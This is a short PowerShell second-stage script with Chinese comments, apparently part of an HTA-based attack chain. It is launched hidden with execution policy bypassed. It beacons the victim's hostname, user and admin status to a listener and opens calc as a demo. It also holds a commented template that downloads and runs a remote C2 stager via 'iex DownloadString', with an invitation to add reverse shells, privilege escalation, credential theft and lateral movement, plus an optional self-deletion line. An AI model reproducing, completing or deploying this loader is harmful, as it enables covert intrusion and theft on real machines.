# ============================================================
#  stage2.ps1 —— HTA 拉下来的二阶段
#  由 x.hta 写到 %TEMP% 后以 -nop -w hidden -ep bypass 执行
#  下面 [PAYLOAD] 段换成你的真东西（C2 stager / 提权 / 横向）
# ============================================================
$ErrorActionPreference = "SilentlyContinue"

# ---- 1. 上线回显：确认主机名 / 用户 / 是否管理员 ----
$h    = $env:COMPUTERNAME
$u    = "$env:USERDOMAIN\$env:USERNAME"
$adm  = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
$url  = "http://127.0.0.1:8080/beacon?lane=stage2&host=$h&user=$([uri]::EscapeDataString($u))&admin=$adm"
try { Invoke-WebRequest -UseBasicParsing -Uri $url -TimeoutSec 5 | Out-Null } catch {}

# ---- 2. Demo：弹计算器（验证链路通） ----
Start-Process calc.exe

# ---- 3. [PAYLOAD] 真武器放这里 ------------------------------
# 例：
#   $c = New-Object Net.WebClient
#   $c.Proxy = $null
#   iex $c.DownloadString("http://your-c2/stager.ps1")
#
#   反弹 shell / 提权 / 抓凭据 / 横向，全往这行下面塞
# ------------------------------------------------------------

# ---- 4. 清理自身（可选） ----
# Remove-Item -Force $MyInvocation.MyCommand.Path
